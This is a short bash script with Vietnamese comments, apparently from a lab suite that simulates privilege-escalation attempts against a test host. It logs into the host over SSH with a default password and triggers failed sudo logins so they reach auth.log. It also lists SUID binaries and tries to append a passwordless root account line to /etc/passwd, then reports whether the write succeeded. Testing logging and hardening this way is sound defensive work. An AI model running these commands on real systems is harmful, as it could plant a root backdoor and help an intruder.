#!/bin/bash
# Thử leo thang quyền: sudo sai mật khẩu (ghi auth.log), liệt kê SUID, thử ghi /etc/passwd.
source "$(dirname "$0")/common.sh"
PASS="${VICTIM_PASSWORD:-Summer2026!}"
banner "Thử leo thang quyền -> $TARGET"
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "victim@$TARGET" 'bash -s' <<'REMOTE'
for i in 1 2 3; do echo 'WrongPass123' | sudo -S id 2>/dev/null; done
sudo -n id 2>/dev/null || true
echo "--- SUID binaries ---"; find / -perm -4000 -type f 2>/dev/null | head
echo 'evil::0:0::/root:/bin/bash' >> /etc/passwd 2>/dev/null && echo "GHI ĐƯỢC /etc/passwd (xấu)" || echo "không ghi được /etc/passwd (tốt)"
REMOTE
